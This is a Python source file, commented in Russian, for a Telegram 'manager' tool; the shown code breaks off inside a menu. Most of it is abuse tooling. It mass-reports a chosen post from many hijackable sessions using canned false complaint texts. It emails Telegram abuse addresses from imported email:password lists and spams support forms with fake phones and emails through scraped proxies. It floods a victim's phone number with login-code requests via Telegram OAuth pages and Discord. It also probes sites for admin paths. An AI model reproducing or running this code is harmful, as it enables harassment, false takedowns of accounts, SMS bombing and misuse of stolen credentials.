#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""manager_lite — однофайловая версия manager.

Запуск:
    python manager_lite.py

Внутри:
  * Жалобы: BestReport (SMTP/Web/мультисайт/коды/парсер/прокси) и жалоба на пост;
  * Управление ТГ функциями: сообщения, реф-ссылки, профили, сессии, подарки,
    юзернеймы, траст, прокси-менеджер, проверка сессий;
  * Steam-аккаунты и добавление аккаунта.

Зависимости: pyrogram, aiohttp, aiosqlite, httpx, beautifulsoup4, telethon.
Ставятся автоматически при первом запуске.
"""

import asyncio
import base64
import glob as glob_mod
import importlib
import itertools
import json
import os
import random
import re
import smtplib
import sqlite3
import string
import subprocess
import sys
import time
from datetime import datetime
from email.header import Header
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from pathlib import Path
from urllib.parse import parse_qs, urlparse, urlsplit


DEFAULT_API_ID = 2040000
DEFAULT_API_HASH = "b18441a1ed609c10b27709141572301d"

API_ID = int(os.environ.get("TELEGRAM_API_ID") or DEFAULT_API_ID)
API_HASH = os.environ.get("TELEGRAM_API_HASH") or DEFAULT_API_HASH

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SESSIONS_DIR = os.path.join(BASE_DIR, "sessions")
STEAM_ACCOUNTS_FILE = os.path.join(BASE_DIR, "steam_accounts.json")
FREE_USERNAMES_FILE = os.path.join(BASE_DIR, "free_usernames.txt")
BR_STATE_FILE = os.path.join(BASE_DIR, "bestreport_lite.json")
BR_PROXY_CACHE_FILE = os.path.join(BASE_DIR, "br_proxy_cache.txt")
PX_DB_PATH = os.path.join(BASE_DIR, "proxies_lite.db")

CONNECT_TIMEOUT = 15
CHECK_TIMEOUT = 40
MAX_MASK_VARIANTS = 200_000
DEFAULT_COUNT = 10
COUNTS_PER_SESSION = 20
PROXY_CACHE_HOURS = 1
SMTP_DELAY = 2.0

_DEPS = {
    "pyrogram": "pyrogram",
    "aiohttp": "aiohttp",
    "aiosqlite": "aiosqlite",
    "httpx": "httpx",
    "bs4": "beautifulsoup4",
    "telethon": "telethon",
}


def _ensure_deps():
    missing = []
    for module, package in _DEPS.items():
        try:
            importlib.import_module(module)
        except ImportError:
            missing.append(package)
    if not missing:
        return
    print("[*] Установка зависимостей: " + ", ".join(missing))
    try:
        subprocess.check_call(
            [sys.executable, "-m", "pip", "install", "--quiet"] + missing
        )
    except Exception:
        print("[!] Не удалось установить. Вручную: pip install " + " ".join(missing))
        sys.exit(1)


_ensure_deps()

import aiohttp
import aiosqlite
import httpx
from bs4 import BeautifulSoup
from pyrogram import Client
from pyrogram.errors import (
    FloodWait,
    RPCError,
    UsernameInvalid,
    UsernameOccupied,
)
from pyrogram.raw.functions.account import (
    CheckUsername,
    GetAuthorizations,
    ResetAuthorization,
)
from pyrogram.raw.functions.messages import Report, StartBot
from pyrogram.raw.types import (
    InputReportReasonChildAbuse,
    InputReportReasonIllegalDrugs,
    InputReportReasonOther,
    InputReportReasonPersonalDetails,
    InputReportReasonPornography,
    InputReportReasonSpam,
    InputReportReasonViolence,
    InputUser,
)


BANNER = r"""
 __  __    _    _   _    _    ____ _____ ____  
|  \/  |  / \  | \ | |  / \  / ___| ____|  _ \ 
| |\/| | / _ \ |  \| | / _ \| |  _|  _| | |_) |
| |  | |/ ___ \| |\  |/ ___ \ |_| | |___|  _ < 
|_|  |_/_/   \_\_| \_/_/   \_\____|_____|_| \_\
"""

REPORT_REASONS = {
    "1": ("Спам", InputReportReasonSpam()),
    "2": ("Другое", InputReportReasonOther()),
    "3": ("Насилие", InputReportReasonViolence()),
    "4": ("Порнография", InputReportReasonPornography()),
    "5": ("Личные данные", InputReportReasonPersonalDetails()),
    "6": ("Запрещенные вещества", InputReportReasonIllegalDrugs()),
    "7": ("Жестокое обращение с детьми", InputReportReasonChildAbuse()),
    "8": ("Своя причина", InputReportReasonOther()),
}

# ─── BestReport: данные ──────────────────────────────────────

GEN_DOMAINS = [
    "gmail.com", "mail.ru", "rambler.ru", "yandex.ru", "outlook.com",
    "hotmail.com", "live.com", "yahoo.com", "aol.com", "icloud.com",
    "zoho.com", "protonmail.com", "gmx.com", "fastmail.com", "tutanota.com",
    "qq.com", "163.com", "126.com", "sina.com", "seznam.cz",
    "wp.pl", "o2.pl", "orange.fr", "sfr.fr", "wanadoo.fr",
    "web.de", "gmx.net", "gmx.de", "mail.com", "libero.it",
    "alice.it", "virgilio.it", "naver.com", "daum.net", "nate.com",
    "hanmail.net", "ziggo.nl", "osnanet.de", "vip.hr", "ukr.net",
    "bigmir.net", "list.ru", "bk.ru", "inbox.ru", "internet.ru",
    "mail.kz", "mail.bg", "t-online.de", "freenet.de", "zoznam.sk",
    "centrum.cz", "posteo.net", "tut.by", "abv.bg", "tiscali.it",
    "btinternet.com", "laposte.net", "skynet.be", "bluewin.ch", "netcourrier.com",
    "vodafone.it", "terra.com.br", "bol.com.br", "uol.com.br",
]

TEMPLATES = [
    "Пользователь ведёт себя агрессивно и нарушает правила сообщества. Прошу принять меры.",
    "Аккаунт распространяет материалы, нарушающие правила Telegram. Прошу проверить и удалить контент.",
    "Пользователь нарушает правила Telegram, размещая запрещённые материалы. Прошу провести проверку.",
    "Пользователь нарушает правила, публикуя нежелательный контент. Прошу провести модерацию.",
    "Этот аккаунт занимается троллингом и провокациями, что мешает нормальному общению.",
    "Данный пользователь систематически нарушает правила Telegram, распространяет запрещённый контент.",
    "Пользователь ведёт себя неадекватно, оскорбляет других и нарушает правила чата.",
    "Пользователь публикует контент, который нарушает правила Telegram.",
    "Этот аккаунт использует платформу для деструктивных целей. Прошу рассмотреть вопрос блокировки.",
    "Пользователь использует платформу для деструктивных действий. Прошу ограничить доступ.",
    "Аккаунт занимается рассылкой спама, флудом и другими нарушениями. Требуется вмешательство.",
    "Этот аккаунт распространяет мошеннические схемы и вводит людей в заблуждение.",
    "Пользователь ведёт агрессивную политику, оскорбляет других участников и нарушает нормы.",
    "Пользователь ведёт себя провокационно, нарушает нормы Telegram и создаёт негативную атмосферу.",
    "Аккаунт распространяет контент, который может быть опасен для других пользователей.",
    "Аккаунт занимается распространением фейковой информации, что может навредить другим.",
    "Несанкционированная реклама в сообщении. Прошу удалить согласно правилам.",
    "Данное сообщение содержит прямые оскорбления и нарушает правила платформы.",
    "Сообщение распространяет заведомо ложную информацию. Требуется проверка и удаление.",
    "Очевидная провокация с целью разжигания конфликта. Прошу пресечь подобные действия.",
    "Это явный спам, не имеющий отношения к теме обсуждения. Удалите, пожалуйста.",
    "Бессмысленный флуд, затрудняющий нормальное общение. Необходимо удаление.",
    "Аккаунт занимается рассылкой спама, флудом и другими нарушениями. Сообщества Telegram страдают.",
    "Пользователь использует виртуальный номер, угрожает деанонимизацией и фейковой минимизацией.",
    "это сообщение содержит спам",
    "в этом сообщение наблюдаеться спам",
    "тут спам",
    "тут содержиться спам сообщение которое очень задело меня",
    "Ongoing issues: Mass-reporting abuse, Bot-like activity, Toxic behavior. Escalation required.",
    "Pursuant to Community Guidelines v2.3, I formally report malicious conduct including harassment.",
    "This message constitutes clear harassment. Please remove it immediately.",
    "Message contributes nothing but noise. Please enforce anti-flooding rules.",
    "Unsolicited promotional content detected. Violates platform's anti-spam policy.",
    "Good day. I regret to inform you about consistent policy violations by a particular member.",
    "Official notice: The subject account engages in coordinated disruption activities. Per Platform Rules Article 12.",
    "The message contains verifiably false claims. Should be removed per fact-checking policy.",
    "Formal complaint regarding user's consistent violation of community guidelines.",
    "Obvious trolling attempt meant to derail conversation. Action requested.",
    "This appears to be a fraudulent scheme. Immediate removal required.",
    "To the moderation team: This account's behavior constitutes clear violation of ToS §3.1 and §3.4.",
    "Violation breakdown: 1. Hate speech. 2. Doxing attempts. 3. Ban evasion. Request: Permanent suspension.",
    "Legal notice: Unauthorized data collection attempts detected. Violation of GDPR/CCPA evident.",
    "Congratulations on cultivating such a vibrant community where rules are merely decorative.",
    "What the actual hell is wrong with your reporting system? How many more complaints need to be filed?!",
    "Nothing says quality community like allowing this nonsense to flourish.",
    "Genuine question: Is there any actual enforcement of rules? Or is it just for show?",
    "Day 47 of reporting the same garbage behavior. Maybe today's the day someone actually cares?",
    "Ah yes, another valuable contributor making the platform worse by the minute.",
    "Spam. Harassment. Inaction. Pattern?",
    "I give up. Clearly, no one cares about maintaining basic standards here.",
    "Bravo! Another edgelord found safe haven here. When's the Worst Moderated Platform award?",
    "I'm literally losing faith in this platform. How hard is it to ban obvious troublemakers?",
    "Are you kidding me?! How is this account still active after all this trolling? Do your job already!",
    "Absolute joke of moderation! This platform is becoming a troll paradise!",
    "Ban this troll. Thanks.",
    "Dear Team, would you kindly review this matter? The community's quality is deteriorating.",
    "Um... is this really allowed here? Because I'm getting mixed signals about your content policies.",
]

SMTP_SERVERS = {
    "gmail.com": ("smtp.gmail.com", 587, False),
    "yandex.ru": ("smtp.yandex.ru", 465, True),
    "mail.ru": ("smtp.mail.ru", 465, True),
    "rambler.ru": ("smtp.rambler.ru", 465, True),
    "yahoo.com": ("smtp.mail.yahoo.com", 465, True),
    "outlook.com": ("smtp.office365.com", 587, False),
    "icloud.com": ("smtp.mail.me.com", 587, False),
    "aol.com": ("smtp.aol.com", 587, False),
    "zoho.com": ("smtp.zoho.com", 587, False),
    "protonmail.com": ("smtp.protonmail.com", 587, False),
    "t-online.de": ("secure.emailsrvr.com", 587, False),
    "gmx.de": ("mail.gmx.com", 587, False),
    "hotmail.de": ("smtp.live.com", 587, False),
    "web.de": ("smtp.web.de", 587, False),
    "gmx.net": ("mail.gmx.net", 587, False),
    "posteo.de": ("posteo.de", 587, False),
    "mailbox.org": ("smtp.mailbox.org", 587, False),
    "1und1.de": ("smtp.1und1.de", 587, False),
    "strato.de": ("smtp.strato.de", 465, True),
    "fastmail.com": ("smtp.fastmail.com", 587, False),
    "tutanota.com": ("smtp.tutanota.de", 587, False),
    "runbox.com": ("smtp.runbox.com", 587, False),
    "hushmail.com": ("smtp.hushmail.com", 587, False),
    "countermail.com": ("smtp.countermail.com", 465, True),
    "lavabit.com": ("smtp.lavabit.com", 465, True),
    "cock.li": ("mail.cock.li", 587, False),
    "migadu.com": ("smtp.migadu.com", 587, False),
    "mailfence.com": ("smtp.mailfence.com", 587, False),
    "kolabnow.com": ("smtp.kolabnow.com", 587, False),
    "mailnesia.com": ("smtp.mailnesia.com", 587, False),
    "mailcatch.com": ("smtp.mailcatch.com", 587, False),
    "mintemail.com": ("smtp.mintemail.com", 587, False),
    "spamgourmet.com": ("smtp.spamgourmet.com", 587, False),
    "mytemp.email": ("smtp.mytemp.email", 587, False),
    "temp-mail.org": ("smtp.temp-mail.org", 587, False),
    "mailtemp.info": ("smtp.mailtemp.info", 587, False),
    "fakemail.net": ("smtp.fakemail.net", 587, False),
    "sharklasers.com": ("smtp.sharklasers.com", 587, False),
    "ziggo.nl": ("smtp.ziggo.nl", 587, False),
    "osnanet.de": ("smtp.osnanet.de", 587, False),
    "vip.hr": ("mail.vip.hr", 587, False),
}

RECEIVERS = [
    "sms@telegram.org", "dmca@telegram.org", "abuse@telegram.org",
    "sticker@telegram.org", "support@telegram.org", "security@telegram.org",
    "recover@telegram.org", "stopca@telegram.org",
    "info@telegram.org", "spam@telegram.org", "pavel@telegram.org",
    "durov@telegram.org", "ceo@telegram.org", "qa@telegram.org",
]

GITHUB_PROXIES = [
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/http.txt",
    "https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/theriturajps/proxy-list/main/proxies.txt",
    "https://raw.githubusercontent.com/gproxynet/free-proxy-list/main/all.txt",
    "https://raw.githubusercontent.com/stormsia/proxy-list/main/working_proxies.txt",
    "https://raw.githubusercontent.com/maximilianfeix/proxy-scraper/proxy-list/all.txt",
]

FLOOD_SITES = [
    "https://my.telegram.org/auth/send_password",
    "https://translations.telegram.org/auth/request",
    "https://oauth.telegram.org/auth/request?bot_id=1852523856&origin=https%3A%2F%2Fcabinet.presscode.app&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=1093384146&origin=https%3A%2F%2Foff-bot.ru&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=466141824&origin=https%3A%2F%2Fmipped.com&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=5463728243&origin=https%3A%2F%2Fwww.spot.uz",
    "https://oauth.telegram.org/auth/request?bot_id=1733143901&origin=https%3A%2F%2Ftbiz.pro&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=319709511&origin=https%3A%2F%2Ftelegrambot.biz&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=1199558236&origin=https%3A%2F%2Fbot-t.com&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=1803424014&origin=https%3A%2F%2Fru.telegram-store.com&embed=1",
    "https://oauth.telegram.org/auth/request?bot_id=210944655&origin=https%3A%2F%2Fcombot.org&embed=1",
    "https://discord.com/api/v9/auth/register/phone",
]

MULTI_SITES = [
    {"url": "https://telegram.org/support?setln=ru",
     "data": {"tg_feedback_appeal": "", "tg_feedback_email": "", "tg_feedback_phone": ""}},
    {"url": "https://telegram.org/support",
     "data": {"name": "", "email": "", "message": ""}},
]

USERNAME_REGEX = re.compile(r"^[a-zA-Z](?!.*__)[a-zA-Z0-9_]{3,30}[a-zA-Z0-9]$")
VOWELS = list("aeiouy")
CONSONANTS = list("bcdfghjklmnpqrstvwxz")
DIGITS = list(string.digits)
ANY_CHAR = list(string.ascii_lowercase + string.digits + "_")


# ─── мелкий UI ───────────────────────────────────────────────


def ask(prompt: str, default: str = "") -> str:
    suffix = f" (Enter: {default})" if default else ""
    try:
        value = input(f"{prompt}{suffix}> ").strip()
    except EOFError:
        return default
    return value or default


def ask_int(prompt: str, default: int, minimum: int = 1, maximum: int = 10000) -> int:
    raw = ask(prompt, str(default)).strip()
    try:
        value = int(raw)
    except ValueError:
        value = default
    return max(minimum, min(maximum, value))


def _resolve_path(path: str) -> str:
    return path if os.path.isabs(path) else os.path.join(BASE_DIR, path)


def clear() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def _phone(app) -> str:
    me = getattr(app, "me", None)
    return getattr(me, "phone_number", None) or getattr(app, "name", "?")


def _name(app) -> str:
    return getattr(app, "name", "?")


# ─── сессии и выбор аккаунтов ────────────────────────────────


def ensure_sessions_dir() -> None:
    os.makedirs(SESSIONS_DIR, exist_ok=True)


def session_stems():
    ensure_sessions_dir()
    return sorted(
        name[:-len(".session")]
        for name in os.listdir(SESSIONS_DIR)
        if name.endswith(".session")
    )


async def load_accounts():
    ensure_sessions_dir()
    stems = session_stems()
    accounts = []
    if not stems:
        print("В папке sessions нет файлов сессий.")
        return accounts

    print(f"Загрузка сессий ({len(stems)})...")
    for stem in stems:
        path = os.path.join(SESSIONS_DIR, stem)
        app = Client(path, api_id=API_ID, api_hash=API_HASH, no_updates=True)
        try:
            await app.start()
            app.me = await app.get_me()
            app.session_file_path = path + ".session"
            app._lite_stem = stem
            print(f"УСПЕХ | [{stem}] | +{getattr(app.me, 'phone_number', '?')}")
            accounts.append(app)
        except Exception as exc:
            print(f"ОШИБКА | [{stem}] | {exc}")
            try:
                await app.stop()
            except Exception:
                pass
    return accounts


def select_accounts(accounts):
    if not accounts:
        print("Нет активных аккаунтов.")
        return []

    print("\n=== ВЫБОР ЦЕЛЕВЫХ АККАУНТОВ ===")
    print(" 0. Использовать ВСЕ аккаунты")
    for idx, app in enumerate(accounts, 1):
        me = getattr(app, "me", None)
        phone = getattr(me, "phone_number", "Неизвестно")
        name = getattr(me, "first_name", "Неизвестно")
        print(f" [{idx}] {name} (+{phone})")

    raw = input(
        "Укажите номера через запятую (например: 1,3) или '0' для всех: "
    ).strip()
    if raw in ("", "0"):
        return accounts

    selected = []
    seen = set()
    for part in raw.split(","):
        part = part.strip()
        if not part.isdigit():
            continue
        idx = int(part)
        if 1 <= idx <= len(accounts) and idx not in seen:
            seen.add(idx)
            selected.append(accounts[idx - 1])
    return selected


# ─── жалоба на пост ──────────────────────────────────────────


def parse_post_link(link: str):
    match = re.search(r"t\.me/(?:c/)?([a-zA-Z0-9_]+|\d+)/(\d+)", link)
    if not match:
        return None, None
    channel, msg_id = match.group(1), int(match.group(2))
    if str(channel).isdigit():
        channel_str = str(channel)
        if not channel_str.startswith("-100"):
            channel = int(f"-100{channel_str}")
        else:
            channel = int(channel_str)
    return channel, msg_id


async def run_report(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return

    link = ask("Ссылка на пост")
    channel, msg_id = parse_post_link(link)
    if not channel or not msg_id:
        print("Неверная ссылка.")
        return

    print("\nПричины:")
    for key, (label, _) in REPORT_REASONS.items():
        print(f" [{key}] {label}")

    choice = ask("Выбор (1-8)", "1")
    _, reason = REPORT_REASONS.get(choice, REPORT_REASONS["1"])
    comment = ask("Комментарий", "Violation")

    for idx, app in enumerate(targets, 1):
        try:
            chat = await app.get_chat(channel)
            peer = await app.resolve_peer(chat.id)
            await app.invoke(
                Report(
                    peer=peer,
                    id=[msg_id],
                    reason=reason,
                    message=comment,
                )
            )
            print(f"[{idx}] Отправлено с +{_phone(app)}")
        except Exception as exc:
            print(f"[{idx}] Ошибка на {_name(app)}: {exc}")


# ─── BestReport (lite) ───────────────────────────────────────


def _br_state():
    state = {"senders": [], "emails": []}
    if os.path.exists(BR_STATE_FILE):
        try:
            with open(BR_STATE_FILE, encoding="utf-8") as handle:
                data = json.load(handle)
            if isinstance(data, dict):
                if isinstance(data.get("senders"), list):
                    state["senders"] = data["senders"]
                if isinstance(data.get("emails"), list):
                    state["emails"] = data["emails"]
        except Exception:
            pass
    return state


def _br_save_state(state) -> None:
    with open(BR_STATE_FILE, "w", encoding="utf-8") as handle:
        json.dump(state, handle, ensure_ascii=False, indent=2)


def br_gen_email() -> str:
    local = "".join(
        random.choices(string.ascii_lowercase + string.digits, k=random.randint(8, 12))
    )
    return f"{local}@{random.choice(GEN_DOMAINS)}"


def br_gen_phone() -> str:
    prefixes = ["+79", "+790", "+791", "+792", "+793", "+795", "+796", "+798", "+799"]
    return random.choice(prefixes) + "".join(random.choices("0123456789", k=9))


async def br_get_proxies():
    if os.path.exists(BR_PROXY_CACHE_FILE):
        age = time.time() - os.path.getmtime(BR_PROXY_CACHE_FILE)
        if age < PROXY_CACHE_HOURS * 3600:
            with open(BR_PROXY_CACHE_FILE, encoding="utf-8") as handle:
                return [line.strip() for line in handle if line.strip()]

    raw = []
    timeout = aiohttp.ClientTimeout(total=10)
    async with aiohttp.ClientSession() as session:
        for url in GITHUB_PROXIES:
            try:
                async with session.get(url, timeout=timeout) as response:
                    if response.status == 200:
                        text = await response.text()
                        raw.extend(
                            line.strip() for line in text.splitlines() if line.strip()
                        )
            except Exception:
                pass

        proxies = list(
            {f"http://{item}" if "://" not in item else item for item in raw}
        )
        alive = []
        semaphore = asyncio.Semaphore(50)

        async def check(proxy):
            async with semaphore:
                try:
                    async with session.get(
                        "https://telegram.org", proxy=proxy, timeout=5
                    ) as response:
                        if response.status == 200:
                            alive.append(proxy)
                except Exception:
                    pass

        await asyncio.gather(*(check(proxy) for proxy in proxies[:300]))

    with open(BR_PROXY_CACHE_FILE, "w", encoding="utf-8") as handle:
        handle.write("\n".join(alive))
    return alive


def _br_sender_values(sender):
    if isinstance(sender, dict):
        return sender.get("email", ""), sender.get("password", "")
    if isinstance(sender, (list, tuple)) and len(sender) >= 2:
        return sender[0], sender[1]
    return "", ""


async def br_run_smtp(subject: str, body, count: int) -> None:
    senders = _br_state().get("senders") or []
    if not senders:
        print("Нет сендеров. Сначала импортируй senders.txt (пункт 10).")
        return

    sent = failed = 0
    subject = subject or "Report"
    for sender in senders:
        email, password = _br_sender_values(sender)
        if not email or not password:
            continue
        domain = email.split("@")[-1].lower()
        host, port, use_ssl = SMTP_SERVERS.get(
            domain, ("smtp.gmail.com", 587, False)
        )
        for receiver in RECEIVERS:
            if sent >= count:
                break
            message = MIMEMultipart()
            message["From"] = email
            message["To"] = receiver
            message["Subject"] = Header(subject, "utf-8")
            message.attach(
                MIMEText(body or random.choice(TEMPLATES), "plain", "utf-8")
            )
            try:
                if use_ssl:
                    server = smtplib.SMTP_SSL(host, port, timeout=15)
                else:
                    server = smtplib.SMTP(host, port, timeout=15)
                    server.starttls()
                server.login(email, password)
                server.sendmail(email, receiver, message.as_string())
                server.quit()
                sent += 1
            except Exception:
                failed += 1
            await asyncio.sleep(SMTP_DELAY)
        if sent >= count:
            break
    print(f"Успешно: {sent} | Ошибок: {failed}")


async def _br_proxies_or_empty():
    try:
        return await br_get_proxies()
    except Exception:
        return []


async def br_run_web(text, count: int) -> None:
    proxies = await _br_proxies_or_empty()
    sent = failed = 0
    async with aiohttp.ClientSession() as session:
        for _ in range(count):
            phone, email = br_gen_phone(), br_gen_email()
            body = text or random.choice(TEMPLATES)
            proxy = random.choice(proxies) if proxies else None
            try:
                async with session.post(
                    "https://telegram.org/support?setln=ru",
                    data={"text": body, "number": phone, "email": email},
                    proxy=proxy,
                    timeout=15,
                ) as response:
                    if response.status == 200:
                        sent += 1
                    else:
                        failed += 1
            except Exception:
                failed += 1
            await asyncio.sleep(1.0)
    print(f"Успешно: {sent} | Ошибок: {failed}")


async def br_run_multi_site(text, count: int) -> None:
    proxies = await _br_proxies_or_empty()
    sent = 0
    async with aiohttp.ClientSession() as session:
        for _ in range(count):
            proxy = random.choice(proxies) if proxies else None
            for site in MULTI_SITES:
                data = dict(site["data"])
                if "tg_feedback_appeal" in data:
                    data["tg_feedback_appeal"] = text or random.choice(TEMPLATES)
                    data["tg_feedback_email"] = br_gen_email()
                    data["tg_feedback_phone"] = br_gen_phone()
                else:
                    data["name"] = "User"
                    data["email"] = br_gen_email()
                    data["message"] = text or random.choice(TEMPLATES)
                try:
                    async with session.post(
                        site["url"], data=data, proxy=proxy, timeout=15
                    ) as response:
                        if response.status == 200:
                            sent += 1
                except Exception:
                    pass
                await asyncio.sleep(0.5)
    print(f"Отправлено: {sent}")


async def br_run_flood(phone: str, rounds: int) -> None:
    total = 0
    async with aiohttp.ClientSession() as session:
        for _ in range(rounds):
            for url in FLOOD_SITES:
                try:
                    await session.post(
                        url,
                        data={"phone": phone},
                        headers={"User-Agent": "Mozilla/5.0"},
                        timeout=10,
                        allow_redirects=True,
                    )
                    total += 1
                except Exception:
                    pass
                await asyncio.sleep(0.5)
    print(f"Номер: {phone} | Запросов: {total}")


async def br_run_telegram_report(accounts) -> None:
    targets = select_accounts(accounts)
    if not targets:
        return
    link = ask("Ссылка на пост")
    channel, msg_id = parse_post_link(link)
    if not channel or not msg_id:
        print("Неверная ссылка.")
        return
    limit = ask_int("Жалоб на аккаунт", COUNTS_PER_SESSION, 1, 500)

    good = bad = 0
    for idx, app in enumerate(targets, 1):
        try:
            chat = await app.get_chat(channel)
            peer = await app.resolve_peer(chat.id)
            for _ in range(limit):
                await app.invoke(
                    Report(
                        peer=peer,
                        id=[msg_id],
                        reason=InputReportReasonSpam(),
                        message=random.choice(TEMPLATES),
                    )
                )
            good += 1
            print(f"[{idx}] +{_phone(app)}: {limit} жалоб")
        except Exception as exc:
            bad += 1
            print(f"[{idx}] ошибка {_name(app)}: {exc}")
        await asyncio.sleep(0.5)
    print(f"Успешно: {good} | Ошибок: {bad}")


async def br_parser_whois(domain: str) -> None:
    try:
        import whois
    except ImportError:
        print("Модуль whois не установлен: pip install python-whois")
        return
    try:
        result = await asyncio.to_thread(whois.whois, domain)
        print(
            {
                "domain": result.domain_name,
                "created": str(result.creation_date),
                "expires": str(result.expiration_date),
                "registrar": result.registrar,
                "ns": result.name_servers,
            }
        )
    except Exception as exc:
        print(f"Ошибка: {exc}")


async def br_parser_ip(ip: str) -> None:
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(
                f"http://ip-api.com/json/{ip}",
                timeout=aiohttp.ClientTimeout(total=8),
            ) as response:
                print(await response.json())
    except Exception as exc:
        print(f"Ошибка: {exc}")


async def br_parser_subdomain(domain: str, wordlist_path: str) -> None:
    path = _resolve_path(wordlist_path)
    if not os.path.exists(path):
        print(f"Wordlist не найден: {path}")
        return
    with open(path, encoding="utf-8", errors="ignore") as handle:
        words = [line.strip() for line in handle if line.strip()]
    found = []
    semaphore = asyncio.Semaphore(50)

    async def probe(sub):
        async with semaphore:
            try:
                await asyncio.get_running_loop().getaddrinfo(
                    f"{sub}.{domain}", 80
                )
                found.append(f"{sub}.{domain}")
            except Exception:
                pass

    await asyncio.gather(*(probe(word) for word in words))
    print("\n".join(found) if found else "(не найдено)")


async def br_parser_dump(url: str, out_path: str) -> None:
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(
                url, timeout=aiohttp.ClientTimeout(total=15)
            ) as response:
                html = await response.text()
        soup = BeautifulSoup(html, "html.parser")
        target = _resolve_path(out_path)
        with open(target, "w", encoding="utf-8") as handle:
            handle.write(soup.prettify())
        print(f"Сохранено: {target}")
    except Exception as exc:
        print(f"Ошибка: {exc}")


async def br_parser_admin(domain: str, wordlist_path: str) -> None:
    path = _resolve_path(wordlist_path)
    if not os.path.exists(path):
        print(f"Wordlist не найден: {path}")
        return
    with open(path, encoding="utf-8", errors="ignore") as handle:
        words = [line.strip() for line in handle if line.strip()]
    found = []
    semaphore = asyncio.Semaphore(30)

    async def probe(word):
        async with semaphore:
            try:
                async with aiohttp.ClientSession() as session:
                    async with session.head(
                        f"https://{domain}/{word}",
                        timeout=aiohttp.ClientTimeout(total=5),
                        allow_redirects=False,
                    ) as response:
                        if response.status in (200, 301, 302, 401, 403):
                            found.append(
                                f"https://{domain}/{word} ({response.status})"
                            )
            except Exception:
                pass

    await asyncio.gather(*(probe(word) for word in words))
    print("\n".join(found) if found else "(не найдено)")


async def br_run_parser_menu() -> None:
    print("1=whois, 2=ip, 3=subdomain, 4=dump, 5=admin")
    choice = ask("Пункт").strip()
    if choice == "1":
        await br_parser_whois(ask("Домен"))
    elif choice == "2":
        await br_parser_ip(ask("IP"))
    elif choice == "3":
        await br_parser_subdomain(
            ask("Домен"),
            ask("Wordlist", "wordlist.txt"),
        )
    elif choice == "4":
        await br_parser_dump(
            ask("URL"),
            ask("Файл", "dump.html"),
        )
    elif choice == "5":
        await br_parser_admin(
            ask("Домен"),
            ask("Wordlist", "admin.txt"),
        )
    else:
        print("Неверный выбор.")


def br_import_emails(path: str) -> None:
    path = _resolve_path(path)
    if not os.path.exists(path):
        print(f"Файл не найден: {path}")
        return
    state = _br_state()
    added = 0
    with open(path, encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            item = line.strip()
            if item and "@" in item and not item.startswith("#"):
                if item not in state["emails"]:
                    state["emails"].append(item)
                    added += 1
    _br_save_state(state)
    print(f"Добавлено: {added} / всего: {len(state['emails'])}")


def br_import_senders(path: str) -> None:
    path = _resolve_path(path)
    if not os.path.exists(path):
        print(f"Файл не найден: {path}")
        return
    state = _br_state()
    existing = {
        _br_sender_values(sender)[0] for sender in state["senders"]
    }
    added = 0
    with open(path, encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            item = line.strip()
            if not item or item.startswith("#") or ":" not in item:
                continue
            email, password = item.split(":", 1)
            email, password = email.strip(), password.strip()
            if not email or not password or email in existing:
                continue
            state["senders"].append(
                {"email": email, "password": password}
            )
            existing.add(email)
            added += 1
    _br_save_state(state)
    print(f"Добавлено: {added} / всего: {len(state['senders'])}")


async def br_run_menu(accounts) -> None:
    while True:
        clear()
        print("=" * 55)
        print(" BEST REPORT (lite)")
        print("=" * 55)
        print(" [1] SMTP жалоба")
        print(" [2] Web жалоба (telegram.org/support)")
        print(" [3] Мультисайтовая жалоба")
        print(" [4] Спам кодами")
        print(" [5] Жалоба аккаунтами (массово)")
        print(" [6] Парсер (whois/ip/subdomain/dump/admin)")
        print(" [7] Проверить сессии")
        print(" [8] Проверить прокси (кэш 1ч)")
        print(" [9] Импорт emails.txt")
        print(" [10] Импорт senders.txt (email:pass)")
        print(" [0] Назад")
        print("")
        choice = ask("Выбор").strip()
        if choice in ("0", ""):
            return

        try:
            if choice == "1":
                subject = ask("Тема", "Report")
                body = ask("Текст (Enter=шаблон)") or None
                count = ask_int("Кол-во", DEFAULT_COUNT, 1, 1000)
                await br_run_smtp(subject, body, count)
            elif choice == "2":
                text = ask("Текст (Enter=шаблон)") or None
                count = ask_int("Кол-во", DEFAULT_COUNT, 1, 1000)
                await br_run_web(text, count)
            elif choice == "3":
                text = ask("Текст (Enter=шаблон)") or None
                count = ask_int("Кол-во", DEFAULT_COUNT, 1, 1000)
                await br_run_multi_site(text, count)
            elif choice == "4":
                phone = ask("Номер", br_gen_phone())
                rounds = ask_int("Кругов", 1, 1, 100)
                await br_run_flood(phone, rounds)
            elif choice == "5":
                await br_run_telegram_report(accounts)
            elif choice == "6":
                await br_run_parser_menu()
            elif choice == "7":
                await run_session_check(accounts)
            elif choice == "8":
                proxies = await br_get_proxies()
                print(f"Живых прокси: {len(proxies)}")
            elif choice == "9":
                br_import_emails(ask("Путь к файлу", "emails.txt"))
            elif choice == "10":
                br_import_senders(ask("Путь к файлу", "senders.txt"))
            else:
                print("Неверный выбор.")
        except KeyboardInterrupt:
            return
        except Exception as exc:
            print(f"Ошибка: {exc}")

        try:
            input("Enter для продолжения...")
        except EOFError:
            return


async def run_reports(accounts) -> None:
    while True:
        clear()
        print("=" * 55)
        print(" ЖАЛОБЫ")
        print("=" * 55)
        print(" [1] BestReport")
